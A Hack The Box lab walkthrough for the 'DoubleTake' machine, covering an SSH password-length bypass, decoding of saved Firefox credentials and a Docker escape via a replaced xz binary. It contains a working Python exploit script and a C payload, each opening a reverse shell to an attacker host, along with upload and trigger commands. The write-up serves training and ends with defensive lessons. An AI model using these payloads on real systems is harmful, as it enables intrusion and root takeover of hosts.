# Hack The Box: DoubleTake

This is my full walkthrough for DoubleTake. I wrote it in the order I worked through the machine, including the initial web dead end, the SSH bypass, credential recovery, and the final Docker escape.

Target: 10.129.x.x  
OS: Linux  
Difficulty: Easy

## What I found

DoubleTake runs the Zentara AI platform inside Docker. The website is protected by Basic Authentication, so the first useful route is through SSH. From there, a Firefox profile reveals credentials for the application, and the deployment feature provides the path from the container to host root.

## Enumeration

~~~bash
nmap -p- --min-rate=1000 -Pn -T4 10.129.x.x
nmap -p22,80 -sC -sV -Pn 10.129.x.x
~~~

Open ports:

~~~text
22/tcp open ssh OpenSSH 10.6
80/tcp open http nginx 1.24.0
~~~

HTTP returned 401 Unauthorized with the Basic Authentication realm Zentara.

## SSH Authentication Bypass

The SSH service runs OpenSSH 10.6 on musl. An oversized password causes musl crypt() to return an asterisk. With the target account's locked shadow value and OpenSSH salt caching, the alpine account can be authenticated after multiple attempts on one transport.

~~~python
import paramiko, sys, time
host = sys.argv[1]
lhost = sys.argv[2]
lport = int(sys.argv[3]) if len(sys.argv) > 3 else 9001
password = "A" * 300
t = paramiko.Transport((host, 22))
t.start_client(timeout=10)
for attempt in range(1, 7):
    try:
        t.auth_password("alpine", password)
        print("[+] authenticated on attempt", attempt)
        break
    except paramiko.AuthenticationException:
        print("[-] denied on attempt", attempt)
if not t.is_authenticated():
    sys.exit("authentication failed")
shell = "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc " + lhost + " " + str(lport) + " >/tmp/f"
channel = t.open_session()
channel.exec_command(shell)
time.sleep(1)
t.close()
~~~

Run:

~~~bash
nc -lvnp 9001
python3 sshole.py 10.129.x.x <ATTACKER_IP> 9001
~~~

The second attempt succeeded and returned a shell as alpine. The presence of /.dockerenv confirmed that the shell was inside a container.

## Firefox Credential Recovery

~~~bash
find /home/alpine -name logins.json
cat /home/alpine/.mozilla/firefox/zentara.default/logins.json
~~~

The Firefox profile contained a saved Zentara login:

~~~json
{
  "hostname": "http://172.17.0.1",
  "encryptedUsername": "Ym9i",
  "encryptedPassword": "Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==",
  "encType": 0
}
~~~

Since encType was 0, the values were only Base64 encoded:

~~~bash
echo Ym9i | base64 -d
echo Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ== | base64 -d
~~~

Credentials:

~~~text
bob:CorrectHorseBatteryStaple
~~~

## User Foothold

~~~bash
ssh bob@10.129.x.x
cat ~/user.txt
~~~

User flag:

~~~text
c0495245b6e783f972f4e4448753c568
~~~

## Zentara and Docker Enumeration

The same credentials authenticated to http://10.129.x.x. Zentara exposed a Deploy feature accepting tar, tar.gz, and tar.xz archives, with a configurable destination path. The status page disclosed the Docker backend. The deployment feature forwarded uploads to the Docker container archive API.

## Docker Escape Through xz

The Docker version is vulnerable to decompressor resolution from the container overlay filesystem. Replacing /usr/bin/xz causes the Docker daemon to execute attacker-controlled code as host root.

Payload:

~~~c
#include <sys/mount.h>
#include <unistd.h>
int main(void) {
    mount("proc", "/proc", "proc", 0, NULL);
    chroot("/proc/1/root");
    chdir("/");
    execl("/bin/bash", "bash", "-c",
          "bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1", NULL);
    return 1;
}
~~~

Compile and package it at the exact path:

~~~bash
gcc -static -o xz xz.c
mkdir -p pkg/usr/bin
cp xz pkg/usr/bin/xz
tar -C pkg -cf plant.tar usr/bin/xz
~~~

Upload the replacement:

~~~bash
curl -u 'bob:CorrectHorseBatteryStaple'   -F 'archive=@plant.tar'   -F 'workspace=/'   http://10.129.x.x/deploy
~~~

## Trigger

Create an xz-compressed archive so the server invokes the replaced binary:

~~~bash
printf x > trigger_input
tar -cf - trigger_input | xz > trigger.tar.xz
nc -lvnp 4444
curl -u 'bob:CorrectHorseBatteryStaple'   -F 'archive=@trigger.tar.xz'   -F 'workspace=/workspace'   http://10.129.x.x/deploy
~~~

An HTTP 500 response is expected because the reverse shell is opened before the request completes. The listener receives root:

~~~bash
id
cat /root/root.txt
~~~

~~~text
uid=0(root) gid=0(root) groups=0(root)
f50a3f5a18dcd5c7b6f82f306b4de65f
~~~

## Flags

~~~text
User flag: c0495245b6e783f972f4e4448753c568
Root flag: f50a3f5a18dcd5c7b6f82f306b4dexxxxx
~~~

## Lessons Learned

- Do not expose locked accounts to password authentication.
- Protect browser profiles with a master password.
- Never reuse credentials across services.
- Validate archive paths and decompression helpers.
- Do not let untrusted users overwrite executable files used by Docker.

